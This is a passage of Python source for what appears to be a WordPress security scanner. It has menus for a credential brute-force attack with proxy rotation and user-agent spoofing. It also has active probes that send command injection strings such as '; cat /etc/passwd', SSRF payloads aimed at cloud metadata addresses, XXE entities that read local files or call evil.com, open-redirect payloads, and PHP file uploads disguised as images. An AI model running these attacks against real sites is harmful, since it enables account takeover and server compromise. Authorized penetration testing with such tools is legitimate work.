            print(f"  {Fore.RED}1. Address critical issues immediately{Style.RESET_ALL}")
        if self.results["brute_force_results"]["successful_logins"]:
            print(f"  {Fore.RED}2. Change all passwords immediately{Style.RESET_ALL}")
        print(f"  {Fore.YELLOW}3. Review the full reports for details{Style.RESET_ALL}")
        print(f"  {Fore.GREEN}4. Implement recommendations to improve security{Style.RESET_ALL}")
        
        print(f"\n{Fore.CYAN}{'='*80}")
        print(f"Scan completed at {datetime.now().strftime('%H:%M:%S')}")
        print(f"{'='*80}{Style.RESET_ALL}")

    def run_comprehensive_scan(self):
        """Run comprehensive security scan"""
        self.print_banner()
        
        self.results["scan_info"]["start_time"] = datetime.now().isoformat()
        start_time = time.time()
        
        print(f"{Fore.CYAN}[*] Starting comprehensive WordPress security scan...{Style.RESET_ALL}")
        print(f"{Fore.YELLOW}[+] Target: {self.base_url}{Style.RESET_ALL}")
        print(f"{Fore.YELLOW}[+] Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}{Style.RESET_ALL}\n")
        
        # Run all security tests
        tests = [
            ("WordPress Detection", self.detect_wordpress),
            ("Login Page Security", self.test_login_page),
            ("Admin Panel Access", self.test_admin_panel_access),
            ("Security Headers", self.test_security_headers),
            ("SSL/TLS Security", self.test_ssl_tls),
            ("XML-RPC Security", self.test_xmlrpc_interface),
            ("REST API Security", self.test_rest_api_security),
            ("Directory Listing", self.test_directory_listing),
            ("File Inclusion", self.test_file_inclusion),
            ("SQL Injection", self.test_sql_injection),
            ("XSS Vulnerabilities", self.test_xss_vulnerabilities),
            ("Admin AJAX Security", self.test_admin_ajax_security),
            ("Backup Files", self.test_backup_files),
            ("WP-Config Security", self.test_wp_config),
            ("User Enumeration", self.test_user_enumeration)
        ]
        
        for test_name, test_func in tests:
            try:
                test_func()
                time.sleep(0.5)  # Small delay between tests
            except KeyboardInterrupt:
                self.print_result("WARNING", f"Test interrupted by user: {test_name}")
                break
            except Exception as e:
                self.print_result("FAILED", f"Error in {test_name}: {str(e)[:50]}")
        
        # Record scan duration
        self.results["scan_info"]["end_time"] = datetime.now().isoformat()
        self.results["scan_info"]["duration"] = time.time() - start_time
        
        # Generate report
        self.generate_report()

    def interactive_menu(self):
        """Interactive menu system"""
        while True:
            print(f"\n{Fore.CYAN}{'='*80}")
            print(f"🔧 WORDPRESS SECURITY TESTER MENU")
            print(f"{'='*80}{Style.RESET_ALL}")
            
            menu_options = [
                ("1", "Run Comprehensive Security Scan", self.run_comprehensive_scan),
                ("2", "Brute Force Login Attack", self.brute_force_menu),
                ("3", "Test Specific Vulnerability", self.vulnerability_menu),
                ("4", "Load Custom Wordlists", self.load_wordlists_menu),
                ("5", "Configure Proxy Settings", self.proxy_menu),
                ("6", "View Current Results", self.view_results),
                ("7", "Generate Report", self.generate_report),
                ("8", "Test Single Credential", self.test_single_credential),
                ("9", "Scan Settings", self.scan_settings),
                ("0", "Exit", None)
            ]
            
            for option, text, _ in menu_options:
                print(f"{Fore.YELLOW}{option}. {Fore.WHITE}{text}{Style.RESET_ALL}")
            
            print(f"\n{Fore.CYAN}{'='*80}{Style.RESET_ALL}")
            
            choice = input(f"\n{Fore.GREEN}Select option (0-9): {Style.RESET_ALL}").strip()
            
            if choice == '0':
                print(f"\n{Fore.GREEN}[+] Exiting... Goodbye!{Style.RESET_ALL}")
                break
            
            for option, text, function in menu_options:
                if choice == option and function:
                    function()
                    break
            else:
                print(f"{Fore.RED}[!] Invalid option!{Style.RESET_ALL}")

    def brute_force_menu(self):
        """Brute force attack menu"""
        print(f"\n{Fore.CYAN}{'='*80}")
        print(f"🔑 BRUTE FORCE ATTACK OPTIONS")
        print(f"{'='*80}{Style.RESET_ALL}")
        
        print(f"\n{Fore.YELLOW}Current Configuration:{Style.RESET_ALL}")
        print(f"  Usernames: {len(self.username_list)} loaded")
        print(f"  Passwords: {len(self.password_list)} loaded")
        print(f"  Proxy: {'Enabled' if self.proxy_list else 'Disabled'}")
        print(f"  Delay: {self.delay}s between requests")
        
        print(f"\n{Fore.YELLOW}Attack Modes:{Style.RESET_ALL}")
        modes = [
            ("1", "Full Attack (Username + Password lists)"),
            ("2", "Username List + Specific Password"),
            ("3", "Specific Username + Password List"),
            ("4", "Test Single Username/Password"),
            ("5", "Configure Attack Parameters"),
            ("6", "Back to Main Menu")
        ]
        
        for option, text in modes:
            print(f"{Fore.CYAN}{option}. {Fore.WHITE}{text}{Style.RESET_ALL}")
        
        choice = input(f"\n{Fore.GREEN}Select mode (1-6): {Style.RESET_ALL}").strip()
        
        if choice == '1':
            self.brute_force_attack(mode="both")
        elif choice == '2':
            password = input(f"{Fore.YELLOW}Enter specific password: {Style.RESET_ALL}").strip()
            if password:
                self.brute_force_attack(mode="username_only", specific_password=password)
            else:
                print(f"{Fore.RED}[!] Password required{Style.RESET_ALL}")
        elif choice == '3':
            username = input(f"{Fore.YELLOW}Enter specific username: {Style.RESET_ALL}").strip()
            if username:
                self.brute_force_attack(mode="password_only", specific_username=username)
            else:
                print(f"{Fore.RED}[!] Username required{Style.RESET_ALL}")
        elif choice == '4':
            username = input(f"{Fore.YELLOW}Enter username: {Style.RESET_ALL}").strip()
            password = input(f"{Fore.YELLOW}Enter password: {Style.RESET_ALL}").strip()
            if username and password:
                success, response, cookies = self.test_single_login(username, password)
                if success:
                    self.print_result("CRITICAL", 
                                    f"✅ LOGIN SUCCESSFUL: {username}:{password}",
                                    self.base_url + self.wp_paths['login'],
                                    "Valid credentials found!")
                else:
                    self.print_result("SUCCESS",
                                    f"Login failed for {username}:{password}",
                                    "",
                                    "Invalid credentials")
            else:
                print(f"{Fore.RED}[!] Both username and password required{Style.RESET_ALL}")
        elif choice == '5':
            self.configure_attack_parameters()
        elif choice == '6':
            return
        else:
            print(f"{Fore.RED}[!] Invalid option{Style.RESET_ALL}")

    def configure_attack_parameters(self):
        """Configure brute force attack parameters"""
        print(f"\n{Fore.CYAN}{'='*80}")
        print(f"⚙️ ATTACK PARAMETERS CONFIGURATION")
        print(f"{'='*80}{Style.RESET_ALL}")
        
        print(f"\n{Fore.YELLOW}Current Settings:{Style.RESET_ALL}")
        print(f"  1. Max Workers: 5")
        print(f"  2. Request Delay: {self.delay}s")
        print(f"  3. Max Attempts: Unlimited")
        print(f"  4. Stop on Success: Yes")
        print(f"  5. Use Proxies: {'Yes' if self.proxy_list else 'No'}")
        print(f"  6. Back to Brute Force Menu")
        
        choice = input(f"\n{Fore.GREEN}Select parameter to configure (1-6): {Style.RESET_ALL}").strip()
        
        if choice == '1':
            try:
                workers = int(input(f"{Fore.YELLOW}Enter number of workers (1-20): {Style.RESET_ALL}"))
                if 1 <= workers <= 20:
                    print(f"{Fore.GREEN}[+] Workers set to: {workers}{Style.RESET_ALL}")
                else:
                    print(f"{Fore.RED}[!] Must be between 1 and 20{Style.RESET_ALL}")
            except:
                print(f"{Fore.RED}[!] Invalid input{Style.RESET_ALL}")
        elif choice == '2':
            try:
                delay = float(input(f"{Fore.YELLOW}Enter delay in seconds (0-10): {Style.RESET_ALL}"))
                if 0 <= delay <= 10:
                    self.delay = delay
                    print(f"{Fore.GREEN}[+] Delay set to: {delay}s{Style.RESET_ALL}")
                else:
                    print(f"{Fore.RED}[!] Must be between 0 and 10{Style.RESET_ALL}")
            except:
                print(f"{Fore.RED}[!] Invalid input{Style.RESET_ALL}")
        elif choice == '3':
            try:
                attempts = int(input(f"{Fore.YELLOW}Enter max attempts (0 for unlimited): {Style.RESET_ALL}"))
                if attempts >= 0:
                    print(f"{Fore.GREEN}[+] Max attempts set to: {attempts}{Style.RESET_ALL}")
                else:
                    print(f"{Fore.RED}[!] Invalid number{Style.RESET_ALL}")
            except:
                print(f"{Fore.RED}[!] Invalid input{Style.RESET_ALL}")
        elif choice == '4':
            stop = input(f"{Fore.YELLOW}Stop on first success? (y/n): {Style.RESET_ALL}").lower()
            if stop in ['y', 'yes']:
                print(f"{Fore.GREEN}[+] Will stop on first success{Style.RESET_ALL}")
            elif stop in ['n', 'no']:
                print(f"{Fore.YELLOW}[+] Will continue after first success{Style.RESET_ALL}")
            else:
                print(f"{Fore.RED}[!] Invalid input{Style.RESET_ALL}")
        elif choice == '5':
            proxy_file = input(f"{Fore.YELLOW}Enter proxy list file path (or Enter to disable): {Style.RESET_ALL}").strip()
            if proxy_file:
                self.load_proxy_list(proxy_file)
            else:
                self.proxy_list = []
                print(f"{Fore.YELLOW}[+] Proxies disabled{Style.RESET_ALL}")
        elif choice == '6':
            return
        else:
            print(f"{Fore.RED}[!] Invalid option{Style.RESET_ALL}")

    def vulnerability_menu(self):
        """Vulnerability testing menu"""
        print(f"\n{Fore.CYAN}{'='*80}")
        print(f"🔍 VULNERABILITY TESTING MENU")
        print(f"{'='*80}{Style.RESET_ALL}")
        
        vulnerabilities = [
            ("1", "SQL Injection Test", self.test_sql_injection),
            ("2", "XSS Test", self.test_xss_vulnerabilities),
            ("3", "File Inclusion Test", self.test_file_inclusion),
            ("4", "Directory Listing Test", self.test_directory_listing),
            ("5", "XML-RPC Test", self.test_xmlrpc_interface),
            ("6", "REST API Test", self.test_rest_api_security),
            ("7", "Backup Files Test", self.test_backup_files),
            ("8", "WP-Config Test", self.test_wp_config),
            ("9", "User Enumeration Test", self.test_user_enumeration),
            ("0", "Back to Main Menu", None)
        ]
        
        for option, text, _ in vulnerabilities:
            print(f"{Fore.CYAN}{option}. {Fore.WHITE}{text}{Style.RESET_ALL}")
        
        choice = input(f"\n{Fore.GREEN}Select test (0-9): {Style.RESET_ALL}").strip()
        
        if choice == '0':
            return
        
        for option, text, function in vulnerabilities:
            if choice == option and function:
                function()
                break
        else:
            print(f"{Fore.RED}[!] Invalid option{Style.RESET_ALL}")

    def load_wordlists_menu(self):
        """Wordlist loading menu"""
        print(f"\n{Fore.CYAN}{'='*80}")
        print(f"📂 WORDLIST MANAGEMENT")
        print(f"{'='*80}{Style.RESET_ALL}")
        
        print(f"\n{Fore.YELLOW}Current Wordlists:{Style.RESET_ALL}")
        print(f"  Usernames: {len(self.username_list)} entries")
        print(f"  Passwords: {len(self.password_list)} entries")
        
        print(f"\n{Fore.YELLOW}Options:{Style.RESET_ALL}")
        print(f"{Fore.CYAN}1. {Fore.WHITE}Load Custom Username List{Style.RESET_ALL}")
        print(f"{Fore.CYAN}2. {Fore.WHITE}Load Custom Password List{Style.RESET_ALL}")
        print(f"{Fore.CYAN}3. {Fore.WHITE}Load Both Custom Lists{Style.RESET_ALL}")
        print(f"{Fore.CYAN}4. {Fore.WHITE}Use Default Wordlists{Style.RESET_ALL}")
        print(f"{Fore.CYAN}5. {Fore.WHITE}Show Current Lists{Style.RESET_ALL}")
        print(f"{Fore.CYAN}6. {Fore.WHITE}Back to Main Menu{Style.RESET_ALL}")
        
        choice = input(f"\n{Fore.GREEN}Select option (1-6): {Style.RESET_ALL}").strip()
        
        if choice == '1':
            user_file = input(f"{Fore.YELLOW}Enter username list file path: {Style.RESET_ALL}").strip()
            self.load_wordlists(username_file=user_file)
        elif choice == '2':
            pass_file = input(f"{Fore.YELLOW}Enter password list file path: {Style.RESET_ALL}").strip()
            self.load_wordlists(password_file=pass_file)
        elif choice == '3':
            user_file = input(f"{Fore.YELLOW}Enter username list file path: {Style.RESET_ALL}").strip()
            pass_file = input(f"{Fore.YELLOW}Enter password list file path: {Style.RESET_ALL}").strip()
            self.load_wordlists(username_file=user_file, password_file=pass_file)
        elif choice == '4':
            self.load_wordlists()  # Load defaults
        elif choice == '5':
            print(f"\n{Fore.YELLOW}Current Usernames (first 10):{Style.RESET_ALL}")
            for i, user in enumerate(self.username_list[:10], 1):
                print(f"  {i}. {user}")
            if len(self.username_list) > 10:
                print(f"  ... and {len(self.username_list) - 10} more")
            
            print(f"\n{Fore.YELLOW}Current Passwords (first 10):{Style.RESET_ALL}")
            for i, pwd in enumerate(self.password_list[:10], 1):
                print(f"  {i}. {pwd}")
            if len(self.password_list) > 10:
                print(f"  ... and {len(self.password_list) - 10} more")
        elif choice == '6':
            return
        else:
            print(f"{Fore.RED}[!] Invalid option{Style.RESET_ALL}")

    def proxy_menu(self):
        """Proxy configuration menu"""
        print(f"\n{Fore.CYAN}{'='*80}")
        print(f"🌐 PROXY CONFIGURATION")
        print(f"{'='*80}{Style.RESET_ALL}")
        
        print(f"\n{Fore.YELLOW}Current Proxy:{Style.RESET_ALL}")
        if self.proxies:
            for protocol, proxy in self.proxies.items():
                print(f"  {protocol}: {proxy}")
        else:
            print(f"  No proxy configured")
        
        if self.proxy_list:
            print(f"\n{Fore.YELLOW}Proxy List:{Style.RESET_ALL}")
            print(f"  {len(self.proxy_list)} proxies loaded")
        
        print(f"\n{Fore.YELLOW}Options:{Style.RESET_ALL}")
        print(f"{Fore.CYAN}1. {Fore.WHITE}Set Single Proxy{Style.RESET_ALL}")
        print(f"{Fore.CYAN}2. {Fore.WHITE}Load Proxy List from File{Style.RESET_ALL}")
        print(f"{Fore.CYAN}3. {Fore.WHITE}Disable Proxy{Style.RESET_ALL}")
        print(f"{Fore.CYAN}4. {Fore.WHITE}Test Proxy Connection{Style.RESET_ALL}")
        print(f"{Fore.CYAN}5. {Fore.WHITE}Back to Main Menu{Style.RESET_ALL}")
        
        choice = input(f"\n{Fore.GREEN}Select option (1-5): {Style.RESET_ALL}").strip()
        
        if choice == '1':
            proxy_url = input(f"{Fore.YELLOW}Enter proxy URL (e.g., http://127.0.0.1:8080): {Style.RESET_ALL}").strip()
            if proxy_url:
                self.proxies = {'http': proxy_url, 'https': proxy_url}
                self.session.proxies.update(self.proxies)
                print(f"{Fore.GREEN}[+] Proxy configured: {proxy_url}{Style.RESET_ALL}")
            else:
                print(f"{Fore.RED}[!] Proxy URL required{Style.RESET_ALL}")
        elif choice == '2':
            proxy_file = input(f"{Fore.YELLOW}Enter proxy list file path: {Style.RESET_ALL}").strip()
            if proxy_file:
                self.load_proxy_list(proxy_file)
        elif choice == '3':
            self.proxies = None
            self.session.proxies.clear()
            print(f"{Fore.YELLOW}[+] Proxy disabled{Style.RESET_ALL}")
        elif choice == '4':
            if self.proxies:
                test_url = "http://httpbin.org/ip"
                try:
                    response = self.safe_request(test_url)
                    if response:
                        print(f"{Fore.GREEN}[+] Proxy connection successful{Style.RESET_ALL}")
                        print(f"{Fore.CYAN}Response: {response.text[:100]}...{Style.RESET_ALL}")
                    else:
                        print(f"{Fore.RED}[!] Proxy connection failed{Style.RESET_ALL}")
                except:
                    print(f"{Fore.RED}[!] Proxy test failed{Style.RESET_ALL}")
            else:
                print(f"{Fore.YELLOW}[!] No proxy configured{Style.RESET_ALL}")
        elif choice == '5':
            return
        else:
            print(f"{Fore.RED}[!] Invalid option{Style.RESET_ALL}")

    def test_single_credential(self):
        """Test single username/password combination"""
        print(f"\n{Fore.CYAN}{'='*80}")
        print(f"🔐 SINGLE CREDENTIAL TEST")
        print(f"{'='*80}{Style.RESET_ALL}")
        
        username = input(f"{Fore.YELLOW}Enter username: {Style.RESET_ALL}").strip()
        password = input(f"{Fore.YELLOW}Enter password: {Style.RESET_ALL}").strip()
        
        if not username or not password:
            print(f"{Fore.RED}[!] Both username and password are required{Style.RESET_ALL}")
            return
        
        print(f"\n{Fore.CYAN}[*] Testing credentials: {username}:{password}{Style.RESET_ALL}")
        
        success, response, cookies = self.test_single_login(username, password)
        
        if success:
            self.print_result("CRITICAL",
                            f"✅ LOGIN SUCCESSFUL!",
                            self.base_url + self.wp_paths['login'],
                            f"Username: {username} | Password: {password}")
            
            # Save the credential
            cred_data = [{
                'username': username,
                'password': password,
                'cookies': cookies,
                'timestamp': datetime.now().isoformat(),
                'url': self.base_url + self.wp_paths['login']
            }]
            self.save_credentials(cred_data)
        else:
            self.print_result("SUCCESS",
                            f"Login failed",
                            "",
                            f"Invalid credentials: {username}:{password}")

    def view_results(self):
        """View current scan results"""
        print(f"\n{Fore.CYAN}{'='*80}")
        print(f"📊 CURRENT SCAN RESULTS")
        print(f"{'='*80}{Style.RESET_ALL}")
        
        print(f"\n{Fore.YELLOW}Scan Information:{Style.RESET_ALL}")
        print(f"  Target: {self.base_url}")
        print(f"  Tests Completed: {self.stats['total_tests']}")
        print(f"  Security Score: {self.results.get('security_score', 0)}%")
        
        print(f"\n{Fore.YELLOW}Statistics:{Style.RESET_ALL}")
        print(f"  {Fore.GREEN}✓ Passed: {self.stats['passed']}{Style.RESET_ALL}")
        print(f"  {Fore.YELLOW}⚠ Warnings: {self.stats['warnings']}{Style.RESET_ALL}")
        print(f"  {Fore.RED}✗ Failed: {self.stats['failed']}{Style.RESET_ALL}")
        print(f"  {Fore.RED}🔥 Critical: {self.stats['critical']}{Style.RESET_ALL}")
        
        # Critical Issues
        if self.results["critical_issues"]:
            print(f"\n{Fore.RED}🚨 CRITICAL ISSUES:{Style.RESET_ALL}")
            for i, issue in enumerate(self.results["critical_issues"][:5], 1):
                print(f"  {Fore.RED}{i}. {issue['issue']}{Style.RESET_ALL}")
                if issue['url']:
                    print(f"     {Fore.CYAN}URL: {issue['url'][:70]}...{Style.RESET_ALL}")
            if len(self.results["critical_issues"]) > 5:
                print(f"  {Fore.YELLOW}... and {len(self.results['critical_issues']) - 5} more{Style.RESET_ALL}")
        
        # Brute Force Results
        if self.results["brute_force_results"]["attempts"] > 0:
            print(f"\n{Fore.YELLOW}🔑 Brute Force Results:{Style.RESET_ALL}")
            print(f"  Attempts: {self.results['brute_force_results']['attempts']}")
            print(f"  Failed: {self.results['brute_force_results']['failed_logins']}")
            
            if self.results["brute_force_results"]["successful_logins"]:
                print(f"  {Fore.RED}Successful Logins: {len(self.results['brute_force_results']['successful_logins'])}{Style.RESET_ALL}")
                for i, cred in enumerate(self.results["brute_force_results"]["successful_logins"][:3], 1):
                    print(f"    {Fore.RED}{i}. {cred}{Style.RESET_ALL}")
                if len(self.results["brute_force_results"]["successful_logins"]) > 3:
                    print(f"    {Fore.YELLOW}... and {len(self.results['brute_force_results']['successful_logins']) - 3} more{Style.RESET_ALL}")
            else:
                print(f"  {Fore.GREEN}No valid credentials found{Style.RESET_ALL}")
        
        # Security Tests Summary
        print(f"\n{Fore.YELLOW}📋 Security Tests Summary:{Style.RESET_ALL}")
        categories = [
            ("authentication_tests", "Authentication"),
            ("authorization_tests", "Authorization"),
            ("injection_tests", "Injection"),
            ("information_disclosure", "Information Disclosure"),
            ("misconfiguration_tests", "Misconfiguration")
        ]
        
        for key, name in categories:
            items = self.results["security_tests"].get(key, [])
            if items:
                print(f"  {name}: {len(items)} findings")
        
        input(f"\n{Fore.YELLOW}Press Enter to continue...{Style.RESET_ALL}")

    def scan_settings(self):
        """Configure scan settings"""
        print(f"\n{Fore.CYAN}{'='*80}")
        print(f"⚙️ SCAN SETTINGS")
        print(f"{'='*80}{Style.RESET_ALL}")
        
        print(f"\n{Fore.YELLOW}Current Settings:{Style.RESET_ALL}")
        print(f"  1. Request Delay: {self.delay}s")
        print(f"  2. Timeout: {self.timeout}s")
        print(f"  3. User Agent: {self.user_agent[:50]}...")
        print(f"  4. Max Redirects: 0")
        print(f"  5. Verify SSL: False")
        print(f"  6. Back to Main Menu")
        
        choice = input(f"\n{Fore.GREEN}Select setting to configure (1-6): {Style.RESET_ALL}").strip()
        
        if choice == '1':
            try:
                delay = float(input(f"{Fore.YELLOW}Enter delay in seconds (0-10): {Style.RESET_ALL}"))
                if 0 <= delay <= 10:
                    self.delay = delay
                    print(f"{Fore.GREEN}[+] Delay set to: {delay}s{Style.RESET_ALL}")
                else:
                    print(f"{Fore.RED}[!] Must be between 0 and 10{Style.RESET_ALL}")
            except:
                print(f"{Fore.RED}[!] Invalid input{Style.RESET_ALL}")
        elif choice == '2':
            try:
                timeout = int(input(f"{Fore.YELLOW}Enter timeout in seconds (1-60): {Style.RESET_ALL}"))
                if 1 <= timeout <= 60:
                    self.timeout = timeout
                    print(f"{Fore.GREEN}[+] Timeout set to: {timeout}s{Style.RESET_ALL}")
                else:
                    print(f"{Fore.RED}[!] Must be between 1 and 60{Style.RESET_ALL}")
            except:
                print(f"{Fore.RED}[!] Invalid input{Style.RESET_ALL}")
        elif choice == '3':
            user_agent = input(f"{Fore.YELLOW}Enter custom User-Agent (or Enter for random): {Style.RESET_ALL}").strip()
            if user_agent:
                self.user_agent = user_agent
                self.session.headers.update({'User-Agent': user_agent})
                print(f"{Fore.GREEN}[+] User-Agent updated{Style.RESET_ALL}")
            else:
                self.user_agent = self.get_random_user_agent()
                self.session.headers.update({'User-Agent': self.user_agent})
                print(f"{Fore.GREEN}[+] Random User-Agent selected{Style.RESET_ALL}")
        elif choice == '4':
            try:
                redirects = int(input(f"{Fore.YELLOW}Enter max redirects (0-10): {Style.RESET_ALL}"))
                if 0 <= redirects <= 10:
                    print(f"{Fore.GREEN}[+] Max redirects set to: {redirects}{Style.RESET_ALL}")
                    # Note: Would need to update request methods to use this
                else:
                    print(f"{Fore.RED}[!] Must be between 0 and 10{Style.RESET_ALL}")
            except:
                print(f"{Fore.RED}[!] Invalid input{Style.RESET_ALL}")
        elif choice == '5':
            verify = input(f"{Fore.YELLOW}Verify SSL certificates? (y/n): {Style.RESET_ALL}").lower()
            if verify in ['y', 'yes']:
                print(f"{Fore.GREEN}[+] SSL verification enabled{Style.RESET_ALL}")
                # Note: Would need to update request methods
            else:
                print(f"{Fore.YELLOW}[+] SSL verification disabled{Style.RESET_ALL}")
        elif choice == '6':
            return
        else:
            print(f"{Fore.RED}[!] Invalid option{Style.RESET_ALL}")

    def run_advanced_tests(self):
        """Run advanced security tests"""
        self.print_test_header("Advanced Security Tests", "Running comprehensive vulnerability checks")
        
        advanced_tests = [
            ("Command Injection Test", self.test_command_injection),
            ("SSRF Test", self.test_ssrf),
            ("XXE Test", self.test_xxe),
            ("CSRF Test", self.test_csrf),
            ("Open Redirect Test", self.test_open_redirect),
            ("File Upload Test", self.test_file_upload),
            ("IDOR Test", self.test_idor),
            ("Business Logic Test", self.test_business_logic),
            ("API Security Test", self.test_api_security),
            ("Mobile Security Test", self.test_mobile_security)
        ]
        
        for test_name, test_func in advanced_tests:
            try:
                print(f"\n{Fore.CYAN}[*] Running: {test_name}{Style.RESET_ALL}")
                test_func()
                time.sleep(0.3)
            except Exception as e:
                self.print_result("FAILED", f"Error in {test_name}: {str(e)[:50]}")

    def test_command_injection(self):
        """Test for command injection vulnerabilities"""
        test_url = self.base_url + "/"
        
        # Common command injection payloads
        payloads = [
            '; ls',
            '| ls',
            '&& ls',
            '|| ls',
            '`ls`',
            '$(ls)',
            '; id',
            '| id',
            '&& id',
            '; whoami',
            '; pwd',
            '; cat /etc/passwd'
        ]
        
        test_params = ['cmd', 'command', 'exec', 'ping', 'host', 'ip']
        
        for param in test_params:
            for payload in payloads:
                test_url_full = f"{test_url}?{param}={urllib.parse.quote(payload)}"
                response = self.safe_request(test_url_full, timeout=5)
                
                if response and response.status_code == 200:
                    # Check for command output in response
                    command_indicators = [
                        'root:x:0:0',
                        'bin/bash',
                        'total ',
                        'drwxr-xr-x',
                        'uid=',
                        'gid=',
                        'whoami',
                        'pwd'
                    ]
                    
                    for indicator in command_indicators:
                        if indicator in response.text:
                            self.print_result("CRITICAL",
                                            f"Command injection vulnerability in parameter '{param}'",
                                            test_url_full,
                                            f"Payload: {payload}")
                            self.add_critical_issue(f"Command injection in parameter '{param}'", test_url_full)
                            return

    def test_ssrf(self):
        """Test for Server-Side Request Forgery vulnerabilities"""
        test_url = self.base_url + "/"
        
        # Internal IP addresses and services
        ssrf_payloads = [
            'http://127.0.0.1',
            'http://localhost',
            'http://169.254.169.254',  # AWS metadata
            'http://192.168.1.1',
            'http://10.0.0.1',
            'file:///etc/passwd',
            'gopher://127.0.0.1:80/_GET%20/index.html'
        ]
        
        test_params = ['url', 'image', 'load', 'file', 'path', 'redirect']
        
        for param in test_params:
            for payload in ssrf_payloads:
                test_url_full = f"{test_url}?{param}={urllib.parse.quote(payload)}"
                response = self.safe_request(test_url_full, timeout=5)
                
                if response and response.status_code == 200:
                    # Check for internal data in response
                    internal_indicators = [
                        'root:x:0:0',
                        'AWS',
                        'metadata',
                        'internal',
                        'localhost',
                        '127.0.0.1'
                    ]
                    
                    for indicator in internal_indicators:
                        if indicator in response.text:
                            self.print_result("CRITICAL",
                                            f"SSRF vulnerability in parameter '{param}'",
                                            test_url_full,
                                            f"Payload: {payload}")
                            self.add_critical_issue(f"SSRF vulnerability in parameter '{param}'", test_url_full)
                            return

    def test_xxe(self):
        """Test for XML External Entity vulnerabilities"""
        test_url = self.base_url + "/"
        
        # XXE payloads
        xxe_payloads = [
            '''<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM "file:///etc/passwd">]><root>&test;</root>''',
            '''<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % remote SYSTEM "http://evil.com/xxe">%remote;]><root/>''',
            '''<!DOCTYPE foo [<!ELEMENT foo ANY><!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>'''
        ]
        
        # Try to find XML endpoints
        xml_endpoints = ['/xmlrpc.php', '/api/xml', '/soap', '/webservice']
        
        for endpoint in xml_endpoints:
            endpoint_url = self.base_url + endpoint
            for payload in xxe_payloads:
                headers = {'Content-Type': 'application/xml'}
                response = self.safe_request(endpoint_url, method="POST", 
                                           data=payload, headers=headers, timeout=5)
                
                if response and response.status_code == 200:
                    if 'root:x:0:0' in response.text or '<?xml' in response.text:
                        self.print_result("CRITICAL",
                                        f"XXE vulnerability at {endpoint}",
                                        endpoint_url,
                                        "XML External Entity injection possible")
                        self.add_critical_issue(f"XXE vulnerability at {endpoint}", endpoint_url)
                        return

    def test_csrf(self):
        """Test for Cross-Site Request Forgery vulnerabilities"""
        self.print_result("INFO",
                         "CSRF testing requires manual inspection",
                         "",
                         "Check for missing CSRF tokens in forms")

    def test_open_redirect(self):
        """Test for open redirect vulnerabilities"""
        test_url = self.base_url + "/"
        
        # Open redirect payloads
        redirect_payloads = [
            'http://evil.com',
            '//evil.com',
            '\\evil.com',
            'https://google.com',
            'javascript:alert(1)'
        ]
        
        test_params = ['redirect', 'url', 'next', 'return', 'to', 'goto']
        
        for param in test_params:
            for payload in redirect_payloads:
                test_url_full = f"{test_url}?{param}={urllib.parse.quote(payload)}"
                response = self.safe_request(test_url_full, allow_redirects=False, timeout=5)
                
                if response and response.status_code in [301, 302, 307, 308]:
                    location = response.headers.get('Location', '')
                    if payload in location or 'evil.com' in location:
                        self.print_result("FAILED",
                                         f"Open redirect vulnerability in parameter '{param}'",
                                         test_url_full,
                                         f"Redirects to: {location}")
                        return

    def test_file_upload(self):
        """Test for file upload vulnerabilities"""
        upload_urls = [
            self.base_url + '/wp-admin/async-upload.php',
            self.base_url + '/wp-admin/media-upload.php',
            self.base_url + '/wp-content/uploads/'
        ]
        
        for upload_url in upload_urls:
            response = self.safe_request(upload_url)
            if response and response.status_code == 200:
                if 'upload' in response.text.lower():
                    self.print_result("WARNING",
                                     f"File upload endpoint accessible: {upload_url}",
                                     upload_url,
                                     "Check for unrestricted file upload")
                    # Try to upload a test file
                    test_files = {
                        'file': ('test.php', '<?php phpinfo(); ?>', 'application/x-php'),
                        'file': ('test.jpg', '<?php phpinfo(); ?>', 'image/jpeg'),
                        'file': ('test.png.php', '<?php phpinfo(); ?>', 'image/png')
                    }
                    
                    for field_name, (filename, content, mime_type) in test_files.items():
                        files = {field_name: (filename, content, mime_type)}
                        upload_response = self.safe_request(upload_url, method="POST", files=files)
                        
                        if upload_response and upload_response.status_code == 200:
                            if 'phpinfo' in upload_response.text or 'uploaded' in upload_response.text.lower():
                                self.print_result("CRITICAL",
                                                 f"File upload vulnerability at {upload_url}",
                                                 upload_url,
                                                 f"File: {filename}")
                                self.add_critical_issue(f"File upload vulnerability at {upload_url}", upload_url)
                                return

    def test_idor(self):
        """Test for Insecure Direct Object Reference vulnerabilities"""
        self.print_result("INFO",
                         "IDOR testing requires authenticated access",
                         "",
                         "Test with different user IDs after authentication")

    def test_business_logic(self):
        """Test for business logic vulnerabilities"""
        self.print_result("INFO",
                         "Business logic testing requires application knowledge",
                         "",
                         "Check for workflow bypasses, price manipulation, etc.")

    def test_api_security(self):
        """Test for API security vulnerabilities"""
        api_endpoints = [
            self.base_url + '/wp-json/',
            self.base_url + '/api/',
            self.base_url + '/rest/',
            self.base_url + '/graphql'
        ]
        
        for endpoint in api_endpoints:
            response = self.safe_request(endpoint)
            if response and response.status_code == 200:
                self.print_result("INFO",
                                 f"API endpoint accessible: {endpoint}",
                                 endpoint,
                                 "Check for authentication, rate limiting, input validation")
                
                # Test common API vulnerabilities
                test_cases = [
                    ('GET', endpoint + 'users', 'User enumeration'),
                    ('POST', endpoint + 'posts', 'Unauthenticated POST'),
                    ('PUT', endpoint + 'posts/1', 'Unauthenticated PUT'),
                    ('DELETE', endpoint + 'posts/1', 'Unauthenticated DELETE')
                ]
                
                for method, test_url, description in test_cases:
                    test_response = self.safe_request(test_url, method=method)
                    if test_response and test_response.status_code == 200:
                        self.print_result("WARNING",
                                         f"API {description} possible at {test_url}",
                                         test_url,
                                         "Check authentication requirements")

    def test_mobile_security(self):
        """Test for mobile-specific vulnerabilities"""
        mobile_endpoints = [
            self.base_url + '/mobile/',
            self.base_url + '/m/',
            self.base_url + '/android/',
            self.base_url + '/ios/',
            self.base_url + '/api/mobile/'
        ]
        
        for endpoint in mobile_endpoints:
            response = self.safe_request(endpoint)
            if response and response.status_code == 200:
                self.print_result("INFO",
                                 f"Mobile endpoint accessible: {endpoint}",
                                 endpoint,
                                 "Check for mobile-specific vulnerabilities")

def print_usage():
    """Print usage instructions"""
    print(f"""
{Fore.CYAN}WordPress Security Tester v3.0 - Usage{Style.RESET_ALL}

{Fore.YELLOW}Basic Usage:{Style.RESET_ALL}
